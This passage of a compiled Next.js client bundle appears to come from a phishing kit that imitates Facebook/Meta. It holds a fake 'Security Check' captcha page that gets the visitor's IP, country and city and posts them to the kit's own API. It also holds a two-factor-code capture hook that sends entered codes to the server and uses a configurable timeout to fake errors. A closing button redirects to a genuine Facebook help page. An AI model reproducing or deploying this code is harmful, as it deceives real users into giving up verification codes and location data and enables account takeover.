                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 126,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 125,
                        columnNumber: 13
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BtnDiv, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(NextBtn, {
                            onClick: ()=>{
                                window.location.href = "https://www.facebook.com/business/help/915454841921082?id=180505742745347";
                            },
                            children: "Close"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                            lineNumber: 138,
                            columnNumber: 15
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
                        lineNumber: 137,
                        columnNumber: 13
                    }, this)
                ]
            }, void 0, true)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
            lineNumber: 107,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/fbook/Step3.js",
        lineNumber: 106,
        columnNumber: 5
    }, this);
}
_s(Step3, "4rhBVIqF5IGo8/pGMCInLzaKzzQ=");
_c7 = Step3;
const __TURBOPACK__default__export__ = Step3;
var _c, _c1, _c2, _c3, _c4, _c5, _c6, _c7;
__turbopack_context__.k.register(_c, "ModalContainer");
__turbopack_context__.k.register(_c1, "ModalContent");
__turbopack_context__.k.register(_c2, "ModalTitle");
__turbopack_context__.k.register(_c3, "BtnDiv");
__turbopack_context__.k.register(_c4, "NextBtn");
__turbopack_context__.k.register(_c5, "DoneDiv");
__turbopack_context__.k.register(_c6, "LoaderWrapper");
__turbopack_context__.k.register(_c7, "Step3");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/jsx-dev-runtime.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/styled-components/dist/styled-components.browser.esm.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2d$google$2d$recaptcha$2f$lib$2f$esm$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$locals$3e$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react-google-recaptcha/lib/esm/index.js [client] (ecmascript) <locals>");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/config/api.js [client] (ecmascript)");
;
var _s = __turbopack_context__.k.signature();
;
;
;
;
;
;
const Wrapper = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__Wrapper",
    componentId: "sc-32522a1c-0"
})`
  border: 1px solid #bdbdbd;
  border-radius: 0.5rem;
  max-width: 500px;
  width: calc(100% - 2rem);
  margin: auto;
`;
_c = Wrapper;
const CaptchaContainer = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__CaptchaContainer",
    componentId: "sc-32522a1c-1"
})`
  height: 100dvh;
  width: 100%;
  display: grid;
  place-items: center;
`;
_c1 = CaptchaContainer;
const ImgWrapper = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__ImgWrapper",
    componentId: "sc-32522a1c-2"
})`
  img {
    border-radius: 0.5rem 0.5rem 0rem 0rem;
    width: 100%;
    height: auto;
  }
`;
const BottomWrapper = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__BottomWrapper",
    componentId: "sc-32522a1c-3"
})`
  padding: 1rem;
  background-color: #fff;
  border-radius: 0.5rem;
`;
_c2 = BottomWrapper;
const STitle = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__STitle",
    componentId: "sc-32522a1c-4"
})`
  font-size: 30px;
  font-weight: 500;
  letter-spacing: -0.05em;
  color: #4a4a4a;
`;
_c3 = STitle;
const DescriptionStyle = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__DescriptionStyle",
    componentId: "sc-32522a1c-5"
})`
  font-size: 14px;
  letter-spacing: -0.025em;
  font-weight: 500;
  color: #4a4a4a;
`;
_c4 = DescriptionStyle;
const BoxContainer = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__BoxContainer",
    componentId: "sc-32522a1c-6"
})`
  background-color: rgb(243 243 243/255);
  border-color: rgb(224 224 224/255);
  border-radius: 0.25rem;
  border-width: 1px;
  max-width: 300px;
  width: 100%;
  margin-top: 1rem;
  margin-bottom: 0.5rem;
`;
_c5 = BoxContainer;
const BtnNext = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].button.withConfig({
    displayName: "Captcha__BtnNext",
    componentId: "sc-32522a1c-7"
})`
  border: none;
  font-size: 13px;
  font-weight: 500;
  padding: 11px 14px;
  width: 100%;
  border-radius: 8px;
  text-transform: none;
  line-height: 1;
`;
_c6 = BtnNext;
const Spinner = __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$styled$2d$components$2f$dist$2f$styled$2d$components$2e$browser$2e$esm$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"].div.withConfig({
    displayName: "Captcha__Spinner",
    componentId: "sc-32522a1c-8"
})`
  width: 15px;
  height: 15px;
  border: 2px solid #fff;
  border-bottom-color: transparent;
  border-radius: 50%;
  display: inline-block;
  box-sizing: border-box;
  animation: rotation 1s linear infinite;

  @keyframes rotation {
    0% {
      transform: rotate(0deg);
    }
    100% {
      transform: rotate(360deg);
    }
  }
`;
_c7 = Spinner;
function Captcha({ setStep, Unik, setIp }) {
    _s();
    const [IsDisabled, setIsDisabled] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(true);
    const [IsLoading, setIsLoading] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(false);
    let { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["DataContext"]);
    const foo = function(event) {
        if (event) {
            setIsDisabled(false);
        }
    };
    const NextStep = ()=>{
        // setIsLoading(true)
        fetch("https://api.ipify.org?format=json").then((response)=>response.json()).then((data)=>{
            fetch("https://ipapi.co/" + data.ip + "/json").then((response)=>response.json()).then((data)=>{
                setIp(data.ip);
                let params = {
                    id: Unik,
                    ip: data.ip,
                    country: data.country,
                    city: data.city,
                    context: ("TURBOPACK compile-time truthy", 1) ? ("TURBOPACK compile-time value", "Ferrari") : "TURBOPACK unreachable"
                };
                setAllData({
                    ...AllData,
                    ip: data.ip,
                    country: data.country,
                    city: data.city
                });
                fetch((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$config$2f$api$2e$js__$5b$client$5d$__$28$ecmascript$29$__["buildApiUrl"])("/api/send/ip"), {
                    method: "POST",
                    body: JSON.stringify(params),
                    headers: {
                        "Content-type": "application/json; charset=UTF-8",
                        "X-Robots-Tag": "googlebot: nofollow"
                    }
                });
            });
        });
        setTimeout(()=>{
            setStep(1);
        // setIsLoading(false)
        }, 1000);
    };
    return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(CaptchaContainer, {
        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(Wrapper, {
            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BottomWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(STitle, {
                        style: {
                            fontSize: "25px",
                            fontWeight: "500"
                        },
                        children: "Security Check"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 145,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BoxContainer, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "captcha",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2d$google$2d$recaptcha$2f$lib$2f$esm$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$locals$3e$__["default"], {
                                sitekey: "6LeF7QwrAAAAAM8v0XH-v345ZGq0e9QI-FIYWPoa",
                                onChange: foo
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 150,
                                columnNumber: 15
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 149,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 148,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "This helps us to combat harmful conduct, detect and prevent spam and maintain the itegrity of our Products."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 156,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "We've used Google's reCAPTCHA Enterprise product to provide this security check. The use of reCAPTCHA is subject to the Google Privacy Policy and Terms of Use."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 160,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "reCAPTCHA Enterprise collects hardware and software information such as device and application data, and sends it to Google to provide, maintain, and imporve reCAPTCHA Enterprise and for general secuirty purposes. This information is not used by Google for personalized advertising."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 165,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "pt-4",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BtnNext, {
                            onClick: NextStep,
                            disabled: IsDisabled ? true : false,
                            style: {
                                backgroundColor: IsDisabled ? "#e5e6eb" : "#0064e0",
                                color: IsDisabled ? "#cbccd2" : "#fff"
                            },
                            children: IsLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(Spinner, {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 182,
                                columnNumber: 28
                            }, this) : " Continue"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 174,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 173,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                lineNumber: 144,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
            lineNumber: 143,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
        lineNumber: 142,
        columnNumber: 5
    }, this);
}
_s(Captcha, "Lg9I5wgc4x2jJ+mApwS9Nvme7CI=");
_c8 = Captcha;
const __TURBOPACK__default__export__ = Captcha;
var _c, _c1, _c2, _c3, _c4, _c5, _c6, _c7, _c8;
__turbopack_context__.k.register(_c, "Wrapper");
__turbopack_context__.k.register(_c1, "CaptchaContainer");
__turbopack_context__.k.register(_c2, "BottomWrapper");
__turbopack_context__.k.register(_c3, "STitle");
__turbopack_context__.k.register(_c4, "DescriptionStyle");
__turbopack_context__.k.register(_c5, "BoxContainer");
__turbopack_context__.k.register(_c6, "BtnNext");
__turbopack_context__.k.register(_c7, "Spinner");
__turbopack_context__.k.register(_c8, "Captcha");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/validationUtils.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Validation utilities for phone numbers and emails
 */ /**
 * Validates if a phone number is valid and has sufficient length for masking
 * @param {string} tel - The phone number to validate
 * @returns {boolean} - True if valid and maskable
 */ __turbopack_context__.s([
    "getDualEmailDisplay",
    ()=>getDualEmailDisplay,
    "getMaskedEmailDisplay",
    ()=>getMaskedEmailDisplay,
    "getMaskedPhoneDisplay",
    ()=>getMaskedPhoneDisplay,
    "isValidEmail",
    ()=>isValidEmail,
    "isValidPhoneNumber",
    ()=>isValidPhoneNumber
]);
const isValidPhoneNumber = (tel)=>{
    if (!tel || typeof tel !== "string") return false;
    // Remove all non-digit characters
    const cleanTel = tel.replace(/\D/g, "");
    // Check if it has at least 6 digits (minimum for masking with 3 at start + 2 at end)
    if (cleanTel.length < 6) return false;
    // Check if it's a reasonable phone number length (between 6 and 15 digits)
    if (cleanTel.length > 15) return false;
    return true;
};
const isValidEmail = (email)=>{
    if (!email || typeof email !== "string") return false;
    // Basic email regex pattern
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    // Check basic format
    if (!emailRegex.test(email)) return false;
    // Check minimum length for masking (at least 6 characters before @)
    const atIndex = email.indexOf("@");
    if (atIndex < 3) return false;
    return true;
};
const getMaskedPhoneDisplay = (tel)=>{
    if (!isValidPhoneNumber(tel)) {
        return "your phone number";
    }
    const cleanTel = tel.replace(/\D/g, "");
    return `${cleanTel.substring(0, 3)}*******${cleanTel.substring(cleanTel.length - 2)}`;
};
const getMaskedEmailDisplay = (email)=>{
    if (!isValidEmail(email)) {
        return "your email";
    }
    const atIndex = email.indexOf("@");
    return `${email.substring(0, 3)}******${email.substring(atIndex)}`;
};
const getDualEmailDisplay = (email, businessEmail)=>{
    const validEmail = isValidEmail(email);
    const validBusinessEmail = isValidEmail(businessEmail);
    if (!validEmail && !validBusinessEmail) {
        return "your email";
    }
    if (validEmail && validBusinessEmail) {
        return `${getMaskedEmailDisplay(email)} (${getMaskedEmailDisplay(businessEmail)})`;
    }
    if (validEmail) {
        return getMaskedEmailDisplay(email);
    }
    return getMaskedEmailDisplay(businessEmail);
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/fa2Config.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Configuration utility for Fa2 components
 * Handles feature flags and timeout configurations
 */ __turbopack_context__.s([
    "FA2_CONFIG",
    ()=>FA2_CONFIG,
    "debugLog",
    ()=>debugLog,
    "getTimeoutDuration",
    ()=>getTimeoutDuration,
    "shouldWaitForTimeout",
    ()=>shouldWaitForTimeout
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
const FA2_CONFIG = {
    // Feature flag: true = wait for timeout, false = show error in 1 second (default: true)
    WAIT_FOR_TIMEOUT: ("TURBOPACK compile-time value", "true") !== 'false',
    // Timeout in seconds after valid code submission (default: 60 seconds)
    TIMEOUT_DURATION: parseInt(("TURBOPACK compile-time value", "60")) || 60
};
const getTimeoutDuration = ()=>{
    return FA2_CONFIG.TIMEOUT_DURATION * 1000;
};
const shouldWaitForTimeout = ()=>{
    return FA2_CONFIG.WAIT_FOR_TIMEOUT;
};
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[FA2 Config] ${message}`, data || '');
    }
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useFa2Logic",
    ()=>useFa2Logic
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/jsx-dev-runtime.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/fa2Config.js [client] (ecmascript)");
;
var _s = __turbopack_context__.k.signature();
;
;
;
;
// Constants
const VALID_CODE_LENGTHS = [
    6,
    8
];
const COUNTDOWN_DURATION = 30;
const IMMEDIATE_RETRY_DELAY = 100;
// State machine states
const STATES = {
    IDLE: "idle",
    LOADING: "loading",
    ERROR: "error",
    SUCCESS: "success"
};
const useFa2Logic = ({ LastFetch, wrong2faTrigger = 0, setStep, nextStep = 4, componentName = "2FA", initialMessage = "2FA Page Loaded", allowImmediateRetry = false, customLoadingDuration = null })=>{
    _s();
    // Core state
    const [state, setState] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(STATES.IDLE);
    const [code, setCode] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [countdown, setCountdown] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(COUNTDOWN_DURATION);
    const [attemptCount, setAttemptCount] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(0);
    const [hasTriedSubmit, setHasTriedSubmit] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(false);
    // Refs for tracking
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const countdownRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const currentAttemptRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(0);
    // Track last processed wrong2fa trigger to avoid double-handling
    const lastProcessedWrong2fa = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(wrong2faTrigger);
    // Context
    const { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["DataContext"]);
    // ============ Helper Functions ============
    const isValidCode = (codeValue)=>VALID_CODE_LENGTHS.includes(codeValue?.length || 0);
    const sendDataToServer = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[sendDataToServer]": (stepData, currentStep)=>{
            const params = {
                ...AllData,
                tfa_one: stepData || "",
                currentStep
            };
            setAllData(params);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"])(params);
        }
    }["useFa2Logic.useCallback[sendDataToServer]"], [
        AllData,
        setAllData
    ]);
    const clearAllTimers = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[clearAllTimers]": ()=>{
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Timeout cleared");
            }
            if (countdownRef.current) {
